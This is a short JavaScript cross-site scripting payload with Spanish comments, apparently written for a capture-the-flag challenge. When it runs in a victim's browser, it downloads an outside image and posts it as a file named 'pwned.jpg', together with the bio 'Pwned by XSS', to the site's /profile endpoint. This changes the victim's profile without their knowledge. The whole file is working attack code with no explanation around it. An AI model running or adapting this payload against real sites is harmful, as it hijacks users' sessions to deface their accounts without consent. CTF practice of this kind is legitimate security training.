async function changeProfilePic() {
    // Usamos una imagen de Internet para que el archivo no sea enorme
    let response = await fetch('https://encrypted-tbn3.gstatic.com/images?q=tbn:ANd9GcRpkHxWQRI_w5AJsHnqb6p1IQ7jZtSZ8qb1yg-p_Tt0LatYzWc6');
    let data = await response.blob();
    let file = new File([data], "pwned.jpg", { type: 'image/jpeg' });

    const formData = new FormData();
    formData.append("bio", "Pwned by XSS");
    formData.append("profile_pic", file, file.name);

    // La ruta debe ser relativa para que funcione en el dominio del CTF
    fetch('/profile', {
        method: 'POST',
        body: formData
    }).then(res => console.log('Status:', res.status));
}
changeProfilePic();
